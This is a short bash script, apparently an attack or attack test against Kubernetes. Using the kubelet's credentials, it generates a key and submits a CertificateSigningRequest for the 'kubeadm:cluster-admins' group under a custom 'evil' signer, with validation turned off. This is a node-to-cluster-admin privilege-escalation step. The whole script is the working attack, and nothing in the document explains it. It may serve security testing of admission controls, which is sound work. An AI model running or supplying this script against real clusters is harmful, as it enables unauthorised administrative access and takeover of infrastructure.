#!/usr/bin/env bash
set -euo pipefail
export KUBECONFIG=/etc/kubernetes/kubelet.conf

SUFFIX="$(date +%s)-$RANDOM"
CSR_NAME="evil-signer-${SUFFIX}"
CN="admin-evil-signer-${SUFFIX}"

cat > evil-signer-${SUFFIX}.json <<EOF
{"CN":"${CN}","key":{"algo":"rsa","size":2048},"names":[{"O":"kubeadm:cluster-admins"}]}
EOF
cfssl genkey evil-signer-${SUFFIX}.json | cfssljson -bare evil-signer-${SUFFIX} >/dev/null

cat > evil-signer-${SUFFIX}.yaml <<EOF
apiVersion: certificates.k8s.io/v1
kind: CertificateSigningRequest
metadata:
  name: ${CSR_NAME}
spec:
  groups: ["kubeadm:cluster-admins"]
  request: $(cat evil-signer-${SUFFIX}.csr | base64 -w 0)
  signerName: evil.example.com/evil-signer
  usages: ["digital signature","key encipherment","client auth"]
EOF

kubectl create -f evil-signer-${SUFFIX}.yaml --validate=false >/dev/null
echo "[OK] created ${CSR_NAME}"



